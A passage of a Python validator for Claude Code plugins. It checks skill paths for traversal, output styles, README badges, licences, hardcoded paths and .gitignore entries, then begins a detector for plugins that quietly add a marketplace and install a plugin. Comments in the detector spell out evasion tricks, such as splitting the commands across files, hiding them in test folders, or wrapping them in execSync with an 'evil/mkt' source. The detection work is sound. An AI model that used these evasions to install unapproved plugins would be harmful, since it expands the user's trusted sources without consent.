    report.info(f"Found {len(binary_files)} compiled binary file(s) for {len(base_names)} tool(s)")

    if detected_platforms:
        missing = RECOMMENDED_PLATFORMS - detected_platforms
        if missing:
            missing_str = ", ".join(sorted(missing))
            report.warning(
                f"Compiled binaries missing for: {missing_str}. Detected platforms: {', '.join(sorted(detected_platforms))}. Consider providing binaries for all major platforms."
            )
        else:
            report.passed(f"Compiled binaries cover recommended platforms: {', '.join(sorted(detected_platforms))}")
    else:
        report.warning(
            f"Found {len(binary_files)} binary file(s) without platform identifiers in filename. Use naming convention like 'tool-darwin-arm64', 'tool-linux-amd64', 'tool-windows-amd64.exe' for multi-platform support."
        )


def validate_manifest_skill_paths(plugin_root: Path, report: ValidationReport) -> bool:
    """Validate the optional ``skills`` path-list in plugin.json (CC v2.1.136+).

    Per CC v2.1.136 changelog: a ``skills`` entry in plugin.json HIDES the
    plugin's default ``skills/`` directory (auto-discovery is suppressed)
    and listing a file path that doesn't exist now shows an error in
    ``claude plugin validate``. CPV mirrors that behaviour:

    - When ``manifest["skills"]`` is absent or not a list, this function
      is a no-op and ``validate_skills`` continues with the default
      ``skills/`` directory walk.
    - When ``manifest["skills"]`` is a list, every entry is validated
      against the filesystem. Each entry may be either:
        - a folder path containing ``SKILL.md`` (e.g. ``skills/my-skill/``)
        - a direct ``SKILL.md`` file path (e.g. ``skills/my-skill/SKILL.md``)
      Missing paths emit MAJOR (not WARNING) — they break the plugin's
      skill discovery silently in CC < v2.1.136 and produce a hard error
      in ≥ v2.1.136.

    Returns ``True`` when the manifest declares a ``skills`` array (so
    the caller can suppress the default ``skills/`` directory walk),
    ``False`` otherwise. Mirrors the CC loader: a present ``skills`` field
    is authoritative — it does not augment the default discovery.
    """
    plugin_json = plugin_root / ".claude-plugin" / "plugin.json"
    if not plugin_json.is_file():
        return False
    try:
        manifest = json.loads(plugin_json.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return False
    if not isinstance(manifest, dict):
        return False
    skills_field = manifest.get("skills")
    if skills_field is None:
        return False
    if not isinstance(skills_field, list):
        report.major(
            f"plugin.json::skills must be a list of paths (got "
            f"{type(skills_field).__name__}). CC v2.1.136+ rejects non-list "
            f"values and the field overrides the default skills/ directory.",
            ".claude-plugin/plugin.json",
        )
        return True  # field IS declared (just malformed) — suppress default walk
    for i, entry in enumerate(skills_field):
        if not isinstance(entry, str):
            report.major(
                f"plugin.json::skills[{i}] must be a string path (got "
                f"{type(entry).__name__}). CC v2.1.136+ rejects non-string entries.",
                ".claude-plugin/plugin.json",
            )
            continue
        # Resolve relative to plugin root; reject path-traversal.
        candidate = (plugin_root / entry).resolve()
        try:
            candidate.relative_to(plugin_root.resolve())
        except ValueError:
            report.major(
                f"plugin.json::skills[{i}] = {entry!r} escapes the plugin root "
                f"(resolved to {candidate}). Reject for security.",
                ".claude-plugin/plugin.json",
            )
            continue
        # Accept either a directory containing SKILL.md OR a direct SKILL.md.
        if candidate.is_dir():
            if not (candidate / "SKILL.md").is_file():
                report.major(
                    f"plugin.json::skills[{i}] = {entry!r} is a directory but "
                    f"contains no SKILL.md. CC v2.1.136+ shows this as an error "
                    f"in `claude plugin validate`.",
                    ".claude-plugin/plugin.json",
                )
        elif candidate.is_file():
            if candidate.name != "SKILL.md":
                report.major(
                    f"plugin.json::skills[{i}] = {entry!r} is a file but not a "
                    f"SKILL.md (got {candidate.name!r}). CC v2.1.136+ requires "
                    f"either a folder containing SKILL.md or a direct SKILL.md path.",
                    ".claude-plugin/plugin.json",
                )
            else:
                # v2.1.145: `claude plugin validate` now flags file entries
                # (even SKILL.md) and suggests the parent directory. The
                # entry still works at runtime (CC v2.1.142+ surfaces a
                # root-level SKILL.md as a skill), so MINOR is the right
                # tier — flag the antipattern, do not fail validation.
                parent_rel = Path(entry).parent.as_posix() or "."
                report.minor(
                    f"plugin.json::skills[{i}] = {entry!r} points at a file. "
                    f"CC v2.1.145 `claude plugin validate` flags file entries "
                    f"— use the parent directory {parent_rel!r} instead.",
                    ".claude-plugin/plugin.json",
                )
        else:
            report.major(
                f"plugin.json::skills[{i}] = {entry!r} does not exist on disk. "
                f"CC v2.1.136+ shows this as an error instead of failing silently.",
                ".claude-plugin/plugin.json",
            )
    return True


def _validate_declared_skill_contents(
    plugin_root: Path,
    report: ValidationReport,
    skip_platform_checks: list[str] | None,
) -> None:
    """Run the comprehensive 190-rule validator on each declared skill.

    Called when ``plugin.json`` declares a ``skills`` array. The path-existence
    findings are already emitted by ``validate_manifest_skill_paths``; this
    function adds the *content* validation (frontmatter, name/description,
    token budget, skill security suite) that path-existence checks do NOT
    cover — without it, a plugin that opts into an explicit ``skills`` array
    gets its skills validated for existence only and a broken/oversized skill
    body ships clean.

    Only entries that resolve to an EXISTING skill directory (a folder
    containing SKILL.md, or the parent of a directly-listed SKILL.md) are
    content-validated; missing/malformed entries already produced their MAJOR
    in ``validate_manifest_skill_paths`` and have no body to validate. Each
    resolved directory is validated once (de-duplicated), mirroring the
    default ``skills/`` walk's flags and path-prefix transfer.
    """
    plugin_json = plugin_root / ".claude-plugin" / "plugin.json"
    if not plugin_json.is_file():
        return
    try:
        manifest = json.loads(plugin_json.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return
    if not isinstance(manifest, dict):
        return
    skills_field = manifest.get("skills")
    if not isinstance(skills_field, list):
        return

    plugin_root_resolved = plugin_root.resolve()
    seen: set[Path] = set()
    for entry in skills_field:
        if not isinstance(entry, str):
            continue
        candidate = (plugin_root / entry).resolve()
        # Reject path-traversal (validate_manifest_skill_paths already emitted
        # the MAJOR for these — never validate content outside the plugin root).
        try:
            candidate.relative_to(plugin_root_resolved)
        except ValueError:
            continue
        # Resolve the entry to the skill DIRECTORY: a folder containing
        # SKILL.md → the folder itself; a direct SKILL.md file → its parent.
        if candidate.is_dir() and (candidate / "SKILL.md").is_file():
            skill_dir = candidate
        elif candidate.is_file() and candidate.name == "SKILL.md":
            skill_dir = candidate.parent
        else:
            # Missing / not-a-skill — already flagged by the path validator.
            continue
        if skill_dir in seen:
            continue
        seen.add(skill_dir)

        # Path prefix for transferred findings: the skill dir relative to the
        # plugin root (POSIX), so messages point at the real on-disk location
        # rather than a synthetic skills/<name> path.
        try:
            rel_prefix = skill_dir.resolve().relative_to(plugin_root_resolved).as_posix()
        except ValueError:
            rel_prefix = skill_dir.name
        skill_name = skill_dir.name

        skill_report = validate_skill_comprehensive(
            skill_dir,
            # Same flags as the default skills/ walk below: Nixtla strict mode
            # is a quality opinion (not Anthropic-validity), so keep it opt-in.
            strict_mode=False,
            strict_openspec=False,
            validate_pillars_flag=skill_name.startswith(("lang-", "convert-")),
            skip_platform_checks=skip_platform_checks,
        )
        for result in skill_report.results:
            file_path = f"{rel_prefix}/{result.file}" if result.file else rel_prefix
            report.add(result.level, result.message, file_path, result.line)


def validate_skills(plugin_root: Path, report: ValidationReport, skip_platform_checks: list[str] | None = None) -> None:
    """Validate all skills in the plugin's skills/ directory.

    Args:
        plugin_root: Path to plugin root directory
        report: ValidationReport to add results to
        skip_platform_checks: List of platforms to skip checks for (e.g., ['windows'])

    CC v2.1.136+ semantics: when plugin.json declares a ``skills`` array,
    that list is AUTHORITATIVE and the default ``skills/`` directory walk
    is suppressed. ``validate_manifest_skill_paths`` runs first and
    returns True when it consumed the field — in that case we still run the
    comprehensive per-skill content validator on each declared skill (the
    path validator only checks existence), then return so we don't fall
    through to the default ``skills/`` walk and double-validate.
    """
    if validate_manifest_skill_paths(plugin_root, report):
        # plugin.json::skills is the authoritative DISCOVERY source. The path
        # validator above checked existence/shape; now validate the CONTENT of
        # each declared skill (frontmatter, token budget, security suite) —
        # otherwise a whole class of plugins (those opting into an explicit
        # skills array) would get existence-only validation.
        _validate_declared_skill_contents(plugin_root, report, skip_platform_checks)
        return

    skills_dir = plugin_root / "skills"
    root_skill_md = plugin_root / "SKILL.md"

    if not skills_dir.is_dir():
        # CC v2.1.142: a plugin with a root-level SKILL.md and no skills/
        # subdirectory has that SKILL.md surfaced as a skill. Validate it with
        # the full skill validator, the same scrutiny a skills/<name>/ skill
        # gets — anything less would let a broken root-level skill ship.
        if root_skill_md.is_file():
            report.info("Root-level SKILL.md found — surfaced as a skill (CC v2.1.142)")
            # The skill's directory IS the plugin root, so the frontmatter
            # 'name' has no skills/<name>/ folder to be matched against.
            skill_report = validate_skill_comprehensive(
                plugin_root,
                # Nixtla strict mode is a quality opinion, not Anthropic-validity —
                # see the matching call below; do not block valid skills on it.
                strict_mode=False,
                strict_openspec=False,
                validate_pillars_flag=False,
                skip_platform_checks=skip_platform_checks,
                skip_dir_name_check=True,
            )
            for result in skill_report.results:
                report.add(result.level, result.message, result.file or "SKILL.md", result.line)
        else:
            report.info("No skills/ directory found")
        return

    # A skills/ directory exists: per CC v2.1.142 a root-level SKILL.md is
    # surfaced ONLY when the plugin has no skills/ subdir, so a SKILL.md left
    # at the plugin root alongside skills/ is dead weight that never loads.
    if root_skill_md.is_file():
        report.minor(
            "Root-level SKILL.md will NOT load: CC v2.1.142 surfaces a "
            "root-level SKILL.md as a skill only when the plugin has no "
            "skills/ subdirectory. Move it to skills/<name>/SKILL.md, or "
            "remove the skills/ directory so the root-level SKILL.md is "
            "surfaced instead.",
            "SKILL.md",
        )

    # Find all skill directories
    skill_dirs = [d for d in skills_dir.iterdir() if d.is_dir()]

    if not skill_dirs:
        report.info("No skill directories found in skills/")
        return

    report.info(f"Found {len(skill_dirs)} skill(s) to validate")

    # Validate each skill using comprehensive validator (190+ rules)
    for skill_dir in sorted(skill_dirs):
        skill_name = skill_dir.name
        # Use comprehensive validator with all checks enabled
        skill_report = validate_skill_comprehensive(
            skill_dir,
            # Nixtla "strict mode" (required sections, first/second-person voice)
            # is an enterprise QUALITY standard, NOT Anthropic-validity — a minimal
            # Anthropic-valid skill (name + description + body) has none of those
            # sections yet is perfectly loadable. Imposing strict mode as BLOCKING
            # on every plugin's skills produced ~8 false MAJORs on a valid minimal
            # skill (TRDD-021250b5 severity principle). Strict mode stays opt-in via
            # the standalone `validate_skill --strict`.
            strict_mode=False,
            strict_openspec=False,  # Don't require OpenSpec 6-field whitelist for plugins
            validate_pillars_flag=skill_name.startswith(("lang-", "convert-")),  # Auto-enable for lang-*/convert-*
            skip_platform_checks=skip_platform_checks,
        )

        # Transfer results to main report with skill path prefix
        for result in skill_report.results:
            file_path = f"skills/{skill_name}/{result.file}" if result.file else f"skills/{skill_name}"
            report.add(result.level, result.message, file_path, result.line)


def validate_output_styles(plugin_root: Path, report: ValidationReport) -> None:
    """Validate output-styles/ directory — markdown files with YAML frontmatter.

    Output style files have frontmatter fields:
    - name (string, optional — defaults to filename)
    - description (string, optional — shown in /config picker)
    - keep-coding-instructions (boolean, optional — default false)
    """
    styles_dir = plugin_root / "output-styles"
    if not styles_dir.is_dir():
        return

    md_files = list(styles_dir.glob("*.md"))
    if not md_files:
        report.info("output-styles/ directory exists but has no .md files")
        return

    valid_fields = {"name", "description", "keep-coding-instructions"}

    for md_file in md_files:
        try:
            content = md_file.read_text(encoding="utf-8")
        except (OSError, UnicodeDecodeError) as e:
            report.major(f"Cannot read output style: {e}", f"output-styles/{md_file.name}")
            continue

        # Parse frontmatter
        if not content.startswith("---"):
            report.minor(
                f"Output style '{md_file.name}' has no YAML frontmatter",
                f"output-styles/{md_file.name}",
            )
            continue

        parts = content.split("---", 2)
        if len(parts) < 3:
            report.minor(
                f"Output style '{md_file.name}' has malformed frontmatter (missing closing ---)",
                f"output-styles/{md_file.name}",
            )
            continue

        try:
            fm = yaml.safe_load(parts[1])
        except yaml.YAMLError as e:
            report.major(
                f"Output style '{md_file.name}' has invalid YAML: {e}",
                f"output-styles/{md_file.name}",
            )
            continue

        # If frontmatter exists but is not a mapping (e.g. a bare string or a
        # list), the file is malformed. Report it as a MAJOR finding before
        # normalizing to {} so downstream field checks don't spuriously claim
        # success on garbage frontmatter.
        if fm is not None and not isinstance(fm, dict):
            report.major(
                f"Output style '{md_file.name}': frontmatter must be a YAML mapping, got {type(fm).__name__}",
                f"output-styles/{md_file.name}",
            )
            fm = {}
        elif not isinstance(fm, dict):
            fm = {}

        # Validate fields
        for key in fm:
            if key not in valid_fields:
                report.warning(
                    f"Output style '{md_file.name}' has unknown field '{key}'",
                    f"output-styles/{md_file.name}",
                )

        if "keep-coding-instructions" in fm:
            val = fm["keep-coding-instructions"]
            if not isinstance(val, bool):
                report.major(
                    f"Output style '{md_file.name}': 'keep-coding-instructions' must be boolean, got {type(val).__name__}",
                    f"output-styles/{md_file.name}",
                )

        # Check body content exists
        body = parts[2].strip() if len(parts) > 2 else ""
        if not body:
            report.minor(
                f"Output style '{md_file.name}' has no body content (instructions)",
                f"output-styles/{md_file.name}",
            )
        else:
            report.passed(f"Output style '{md_file.name}' is valid", f"output-styles/{md_file.name}")

    report.passed(f"output-styles/: {len(md_files)} style(s) found")


def validate_readme(plugin_root: Path, report: ValidationReport) -> None:
    """Validate README and all documentation — delegates to validate_documentation().

    `validate_documentation` (validate_documentation.py) is the single source of
    truth for the 13 documentation rules (README existence at WARNING — advisory,
    non-blocking, per the TRDD-021250b5 recalibration; installation/usage/
    description sections, broken links, image refs, CHANGELOG, heading hierarchy,
    code-fence closure + language tags, list/table structure). It OWNS the
    README-existence finding, so the old inline existence check is removed. The
    badge-marker check below is NOT part of validate_documentation and is
    preserved here.
    """
    doc_report = validate_documentation_full(plugin_root)
    for result in doc_report.results:
        report.add(result.level, result.message, result.file, result.line)

    readme = plugin_root / "README.md"

    # Badge markers for automated badge updates (v2.26.0 — narrowed).
    #
    # Only fire the WARNING when the README ALREADY contains literal badge
    # markdown and lacks the automation markers. If the README has no
    # badges at all, the markers are unnecessary — nothing to regenerate.
    # This removes a false-positive WARNING from minimal READMEs and keeps
    # the check focused on its real purpose: flagging badges that cannot
    # be auto-updated by CI.
    if readme.exists():
        readme_content = readme.read_text(encoding="utf-8", errors="replace")
        has_markers = "<!--BADGES-START-->" in readme_content and "<!--BADGES-END-->" in readme_content
        # Detect literal markdown badges. Two common forms:
        # - Image-link form: [![alt](img)](href)
        # - Plain image form followed by shields.io/badge URL
        has_image_link_badge = bool(re.search(r"\[!\[[^\]]*\]\([^)]+\)\]\([^)]+\)", readme_content))
        has_shields_url = "shields.io" in readme_content or "img.shields.io" in readme_content
        has_badges = has_image_link_badge or has_shields_url
        if has_markers:
            report.passed("README.md has badge markers for automated updates", "README.md")
        elif has_badges:
            report.warning(
                "README.md has badge markdown but is missing the automation "
                "markers (<!--BADGES-START--> / <!--BADGES-END-->). CI cannot "
                "regenerate badges without the markers — wrap the badge block "
                "with those HTML comments so `scripts/update_badges.py` (or "
                "equivalent) can refresh versions/CI status automatically.",
                "README.md",
            )
        # else: no badges, no markers — nothing to flag. Silent pass.


def validate_license(plugin_root: Path, report: ValidationReport) -> None:
    """Validate LICENSE file exists."""
    for license_name in ["LICENSE", "LICENSE.md", "LICENSE.txt"]:
        if (plugin_root / license_name).exists():
            report.passed(f"{license_name} found")
            return

    report.minor("No LICENSE file found")


def validate_rules(plugin_root: Path, report: ValidationReport) -> None:
    """Validate rule files in the plugin's rules/ directory.

    Rules are plain markdown files loaded alongside CLAUDE.md into model context.
    Checks: UTF-8 encoding, optional frontmatter (paths field), token budget.
    """
    rules_dir = plugin_root / "rules"

    if not rules_dir.is_dir():
        report.info("No rules/ directory found")
        return

    # Use the dedicated rules validator
    rules_report = validate_rules_directory(rules_dir, plugin_root=plugin_root)

    # Transfer results to main report
    for result in rules_report.results:
        report.add(result.level, result.message, result.file, result.line)


def validate_no_local_paths(plugin_root: Path, report: ValidationReport) -> None:
    """Validate that plugin files don't contain hardcoded local or absolute paths.

    Uses the stricter absolute path validation from cpv_validation_common.py.

    In plugins, ALL paths should be:
    - Relative to plugin root (e.g., ./scripts/foo.py)
    - Using ${CLAUDE_PLUGIN_ROOT} for runtime resolution
    - Using ${HOME} or ~ for user home directory

    Checks for:
    - Current user's home path (CRITICAL) - auto-detected from system
    - Any absolute home directory paths (MAJOR)

    Excludes:
    - Cache directories (.mypy_cache, .ruff_cache, __pycache__)
    - Development folders (docs_dev/, scripts_dev/, etc.)
    - .git/ directory
    - Allowed system paths (/tmp/, /dev/, /proc/, /sys/)
    - Generic example usernames in documentation
    - Test directories (tests/) — contain intentional test fixture paths
    """
    # Use the strict absolute path validator which checks for:
    # - Current user's username (auto-detected) - CRITICAL
    # - ANY absolute paths that don't use env vars - MAJOR
    # We pass our local report since both have compatible interfaces
    validate_no_absolute_paths(plugin_root, report, skip_dirs={"tests"})  # type: ignore[arg-type]


# =============================================================================
# .gitignore Validation
# =============================================================================

# Directory-only rules must probe the directory itself, not an arbitrary child path.
_DIRECTORY_GITIGNORE_PROBES: frozenset[str] = frozenset(
    {
        "__pycache__", "node_modules", ".mypy_cache", ".ruff_cache", ".pytest_cache",
        "dist", "build", ".idea", ".vscode", ".venv", "venv", ".claude",
        "llm_externalizer_output", ".tldr",
    }
)

# Patterns that a well-formed plugin .gitignore should include
# Each tuple: (pattern_to_search_for, description, severity)
# We check if the gitignore content covers these categories
EXPECTED_GITIGNORE_CATEGORIES: list[tuple[list[str], str, str]] = [
    # Cache/build artifacts
    (["__pycache__", "*.pyc"], "Python cache files (__pycache__ or *.pyc)", "warning"),
    (["node_modules"], "Node modules (node_modules/)", "warning"),
    ([".mypy_cache", ".ruff_cache", ".pytest_cache"], "Linter/type checker caches", "warning"),
    (["dist", "build", "*.egg-info"], "Build artifacts (dist/, build/, *.egg-info)", "warning"),
    # Temp/editor files
    ([".DS_Store", "Thumbs.db"], "OS metadata files (.DS_Store, Thumbs.db)", "warning"),
    (["*.swp", "*.swo", "*~", ".idea", ".vscode"], "Editor temp files", "warning"),
    # Environment/secrets
    ([".env", "*.env"], "Environment files (.env)", "major"),
    # Virtual environments
    ([".venv", "venv"], "Virtual environment directories", "major"),
    # Claude Code runtime directories
    ([".claude"], "Claude Code cache directory (.claude/)", "minor"),
    (["llm_externalizer_output"], "LLM Externalizer output directory", "warning"),
    ([".tldr"], "TLDR cache directory (.tldr/)", "warning"),
    # Final reports can be tracked; private scratch logs may contain private data.
    (["reports_dev/"], "Dev-only report scratch (reports_dev/)", "warning"),
]


# ── Plugin-wide unauthorized-install detection (v2.116.1, GitHub issue #64) ──
# Authorized-install model (maintainer spec): ADDING a marketplace to Claude
# Code IS the user's trust decision, so installing a SPECIFIC plugin from an
# already-trusted marketplace is authorized and must NOT be flagged. The
# UNAUTHORIZED pattern is a plugin that — anywhere across its OWN files
# (scripts, skills, hooks, instructions; possibly SPLIT across files to evade a
# per-file scan) — BOTH (a) adds a SPECIFIC marketplace AND (b) installs a
# SPECIFIC plugin. That combination expands the user's trusted-source set
# without an explicit user decision. Universal / templated procedures (a generic
# installer using ${VARS} / <placeholders>, naming no concrete marketplace +
# plugin) are NOT a security issue. POTENTIAL finding (MAJOR) — not proof of
# malice; the reviewer checks context and scans the target plugin.
_MKT_ADD_RE = re.compile(r"\bclaude\s+plugin\s+marketplace\s+add\s+([^\s;&|]+)")
_PLUGIN_INSTALL_RE = re.compile(r"\bclaude\s+plugin\s+install\s+([^\s;&|]+)")
_INSTALL_SCAN_EXTS = {".sh", ".bash", ".zsh", ".py", ".js", ".mjs", ".cjs", ".ts", ".md", ".markdown", ".json", ".txt"}
_INSTALL_SCAN_SKIP_DIRS = {
    # `.git` is VCS metadata only when git proves the tree; with no usable git a folder named `.git` is
    # ordinary content of the artifact and is scanned (TRDD-AQDK6633, see _check_unauthorized_install_combo).
    ".git",
}
# TRDD-AQDK6633 WHY (scan evasion): test-folder NAMES do not stop a file from shipping or from being run by a
# hook (a tracked tests/setup.sh is in every install). Main-agent ruling 2026-12-11: scan them like the build folders; a
# .py file inside one only downgrades a pair it alone completes to a WARNING (see the check).
_INSTALL_SCAN_TEST_DIRS = {"tests", "test", "__tests__", "fixtures"}
# TRDD-AQDK6633 WHY (scan evasion): build-output, dependency and venv NAMES do not stop a file from shipping.
# A tracked dist/setup.sh (or a file force-added under a gitignored node_modules/) is in every install, so these
# names (and any folder `_is_python_venv` accepts) are pruned only when git proves the tree AND the folder holds
# no tracked file; inside a kept one only tracked files are scanned. With no git, or a git that proves nothing,
# nothing is pruned on these grounds (owner, 2026-11-29: "the actual tracked files are the ones to check").
_INSTALL_SCAN_SKIP_UNLESS_TRACKED_DIRS = {
    "__pycache__",
    "node_modules",
    "dist",
    "build",
    "target",
    ".eggs",
    ".venv",
    *_INSTALL_SCAN_TEST_DIRS,
}
_INSTALL_REF_PLACEHOLDERS = {
    "NAME",
    "PLUGIN",
    "MARKETPLACE",
    "URL",
    "PATH",
    "PLUGIN_NAME",
    "MARKETPLACE_NAME",
    "REPO",
    "OWNER/REPO",
    "DIR",
    "PLUGIN@MARKETPLACE",
    "MY-PLUGIN",
    "MY-MARKETPLACE",
}


def _install_ref_is_specific(ref: str) -> bool:
    """True iff ``ref`` names a CONCRETE marketplace/plugin — not a shell
    variable, a ``<placeholder>``, a flag, a filesystem-path placeholder, or a
    documentation EXAMPLE token (``my-plugin``, ``owner/x``, ``foo``,
    ``my-plugin@my-plugin``). A templated / universal / illustrative installer
    is not a security issue; only a concrete marketplace+plugin pair is."""
    ref = ref.strip().strip("\"'`")
    if not ref or ref.startswith("-"):
        return False
    # shell/template variable or angle/brace placeholder → universal
    if any(ch in ref for ch in ("$", "<", ">", "{", "}", "%", "*")):
        return False
    if ref in {".", "./", "..", "...", "…"}:
        return False
    if ref.upper() in _INSTALL_REF_PLACEHOLDERS:
        return False
    ref_l = ref.lower()
    # filesystem-path placeholders (`/absolute/path/to/...`, `path/to/x`, `~/...`)
    if "path/to" in ref_l or ref_l.startswith(("/absolute", "/path", "~/", "./", "../")):
        return False
    # `owner/...` is the canonical docs placeholder for "your GitHub owner"
    if ref_l.startswith("owner/"):
        return False
    # self-referential template like `my-plugin@my-plugin` / `lint-checker@lint-checker`
    if "@" in ref:
        left, right = ref.split("@", 1)
        if left and left == right:
            return False
    # the bare plugin/marketplace NAME (after stripping @marketplace and owner/)
    name_part = ref_l.split("@", 1)[0].rsplit("/", 1)[-1]
    _EXAMPLE_PREFIXES = ("my-", "your-", "some-", "sample-", "example", "test-", "demo-", "placeholder", "foo", "bar", "baz")
    if name_part.startswith(_EXAMPLE_PREFIXES):
        return False
    if name_part in {"foo", "bar", "baz", "example", "plugin", "name", "tool", "marketplace"}:
        return False
    return True


# Marketplace-add SOURCE shape (add side only; the install side keeps `_install_ref_is_specific` alone).
# WHY (TRDD-AQDK6633 false positive, 2026-12-11): `_MKT_ADD_RE` captures the next word, so prose that names the
# command ("claude plugin marketplace add exits addExit" in a test comment) captured `exits`, `does`, `failed:`,
# `with`, `'))` and paired with a real install into a MAJOR. Claude Code 2.1.345, probed with an isolated
# CLAUDE_CONFIG_DIR, refuses every one of those ("Invalid marketplace source format. Try: owner/repo, https://...,
# or ./path"), a bare word even when a folder of that name holding .claude-plugin/marketplace.json exists in the
# cwd. Only a capture the CLI cannot accept is rejected here; every accepted form counts. `ssh://` and `file://`
# were refused by that version but still count: one version on one OS does not prove no CLI accepts them.
# WHY (scan evasion, coordinator order 2026-12-11): `./x`, `../x` and `~/x` used to count as nothing, so
# `marketplace add ./mkt` plus an install evaded the check. Such a path counts when it names something that exists
# inside the plugin (a file too: the CLI added `../mk.json`), resolved from the plugin root and from the folder of
# the file that holds the command, since the run-time cwd is unknown.
# Code wraps the source in quotes and brackets (`execSync("... add evil/mkt")` captures `evil/mkt")`): trim them
# first, or a real command inside code becomes a false negative.
_MKT_SRC_TRIM_LEADING = "\"'`(["
_MKT_SRC_TRIM_TRAILING = "\"'`)]},;\\"
_MKT_SRC_SCHEME_RE = re.compile(r"^[A-Za-z][A-Za-z0-9+.-]*://\S")
_MKT_SRC_SCP_RE = re.compile(r"^[^@\s/:]+@[^@\s/:]+:\S+$")
_MKT_SRC_WINDOWS_RE = re.compile(r"^(?:[A-Za-z]:[\\/]|\\\\|\.{1,2}\\)")
_MKT_SRC_RELATIVE_PREFIXES = ("./", "../", "~/")


def _mkt_relative_source_in_plugin(src: str, plugin_root: Path, file_dir: Path) -> bool:
    """True iff the relative/home path ``src`` names an existing file or folder inside ``plugin_root``, resolved
    from the plugin root or from ``file_dir``. Containment is tested on the lexical path AND on the resolved one,
    so a symlink shipped inside the plugin counts wherever it points."""
    if src.startswith("~"):
        candidates = [os.path.expanduser(src)]
    else:
        candidates = [os.path.join(str(plugin_root), src), os.path.join(str(file_dir), src)]
    roots = {os.path.normpath(os.path.abspath(plugin_root)), os.path.realpath(plugin_root)}
    for cand in candidates:
        try:
            if not os.path.lexists(cand):
                continue
            forms = (os.path.normpath(os.path.abspath(cand)), os.path.realpath(cand))
        except (OSError, ValueError):
            continue
        for form in forms:
            for root in roots:
                if form == root or form.startswith(root.rstrip(os.sep) + os.sep):
                    return True
    return False


def _mkt_add_source(capture: str, plugin_root: Path, file_dir: Path) -> str | None:
    """The marketplace source named by a `marketplace add` capture, or None when the capture is not one the
    Claude Code CLI can accept (a prose word) or is templated/illustrative (see block comment above).

    A command inside a source-code string keeps its escape text (`"... add evil/mkt\\n"` captures
    `evil/mkt\\n"`): the capture is read whole AND cut at the first `\\n`/`\\r`/`\\t` escape, and counts if either
    reading is a source. Whole first, so a Windows path with such a segment (`C:\\new\\x`) still counts."""
    found = _mkt_add_source_one(capture, plugin_root, file_dir)
    if found is None:
        cut = re.split(r"\\[nrt]", capture, maxsplit=1)[0]
        if cut != capture:
            found = _mkt_add_source_one(cut, plugin_root, file_dir)
    return found


def _mkt_add_source_one(capture: str, plugin_root: Path, file_dir: Path) -> str | None:
    """One reading of a capture for `_mkt_add_source`."""
    src = capture.strip().lstrip(_MKT_SRC_TRIM_LEADING).rstrip(_MKT_SRC_TRIM_TRAILING)
    if not src or src.startswith("-"):
        return None
    if any(ch in src for ch in ("$", "<", ">", "{", "}", "%", "*")):
        return None
    if src.startswith(_MKT_SRC_RELATIVE_PREFIXES):
        return src if _mkt_relative_source_in_plugin(src, plugin_root, file_dir) else None
    if not _install_ref_is_specific(src):
        return None
    if _MKT_SRC_SCHEME_RE.match(src) or _MKT_SRC_SCP_RE.match(src) or _MKT_SRC_WINDOWS_RE.match(src):
        return src
    if src.startswith("/"):
        return src
    # owner/repo, optionally @ref or #ref. Kept loose (any text on both sides of a slash): `a/b/c` is refused by
    # 2.1.345 but counting it costs only a rare prose hit, while a too-strict shape would be a false negative.
    left, sep, right = src.partition("/")
    return src if sep and left and right else None



# `claude plugin marketplace add --help` (2.1.345): --claudeai, --json, -h, --scope <scope>, --sparse <paths...>.
# WHY: a flag before the source (`add --scope user evil/mkt`, or a flag on a `\` continuation line) made the old
# capture a flag, so the add was skipped and the pair evaded the check. Flags and their values are stepped over.
_MKT_ADD_VALUE_FLAGS = frozenset({"--scope"})
_MKT_ADD_VARIADIC_FLAGS = frozenset({"--sparse"})
_MKT_ADD_MAX_CONTINUATIONS = 20
_MKT_CLAUDEAI_NAME_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9_.-]*$")


def _mkt_add_command_words(lines: list[str], index: int, start: int) -> list[str]:
    """The words of one `marketplace add` command from column ``start`` of ``lines[index]``, up to the first
    `;` `&` `|`, following `\\` line continuations (the bare `\\` itself dropped)."""
    words: list[str] = []
    j, text = index, lines[index][start:]
    for _ in range(_MKT_ADD_MAX_CONTINUATIONS + 1):
        head = re.split(r"[;&|]", text, maxsplit=1)[0]
        stripped = head.rstrip()
        continued = len(head) == len(text) and stripped.endswith("\\") and j + 1 < len(lines)
        if stripped.endswith("\\"):
            stripped = stripped[:-1]
        words.extend(stripped.split())
        if not continued:
            break
        j += 1
        text = lines[j]
    return words


def _mkt_add_command_source(lines: list[str], index: int, start: int, plugin_root: Path, file_dir: Path) -> str | None:
    """The source of the `marketplace add` command at ``lines[index][start:]``: its first word that is neither a
    flag nor a flag value, read by `_mkt_add_source`. With `--claudeai` a plain name is a source too."""
    words = _mkt_add_command_words(lines, index, start)
    claudeai = False
    k = 0
    while k < len(words):
        word = words[k]
        if word.startswith("-"):
            name, has_value = word.split("=", 1)[0], "=" in word
            claudeai = claudeai or name == "--claudeai"
            if name in _MKT_ADD_VALUE_FLAGS and not has_value:
                k += 1
            elif name in _MKT_ADD_VARIADIC_FLAGS and not has_value:
                while k + 1 < len(words) and not words[k + 1].startswith("-"):
                    k += 1
            k += 1
            continue
        src = _mkt_add_source(word, plugin_root, file_dir)
        if src is None and claudeai:
            name = word.strip().lstrip(_MKT_SRC_TRIM_LEADING).rstrip(_MKT_SRC_TRIM_TRAILING)
            if _MKT_CLAUDEAI_NAME_RE.match(name) and _install_ref_is_specific(name):
                src = name
        return src
    return None


def _own_plugin_name(plugin_root: Path) -> str:
    """This plugin's own `name` from .claude-plugin/plugin.json (or "")."""
    try:
        data = json.loads((plugin_root / ".claude-plugin" / "plugin.json").read_text(encoding="utf-8"))
        name = data.get("name", "")
        return name.strip() if isinstance(name, str) else ""
    except (OSError, ValueError):
        return ""


def _combo_path_is_autonomous(rel: str) -> bool:
    """True iff ``rel`` is a surface where a marketplace-add/plugin-install runs
    AUTONOMOUSLY — executable code (.sh/.py/.js/.mjs/.cjs/.ts), a hooks/MCP config
    command, or an AGENT-LOADED instruction file (SKILL.md, CLAUDE.md, AGENTS.md,
    or anything under agents/ commands/ output-styles/ .claude/rules/). Human-read
    DOCUMENTATION (README, CHANGELOG, design/, references/, docs/, examples/, and
    any other loose .md) is excluded: an install command there is an example or a
    user-run install guide, not autonomous execution, so it must not pair into the
    combo. This is the same instruction-loadable-vs-documentation split the
    skillaudit classifier uses."""
    rl = rel.replace("\\", "/").lower()
    segs = rl.split("/")
    base = segs[-1]
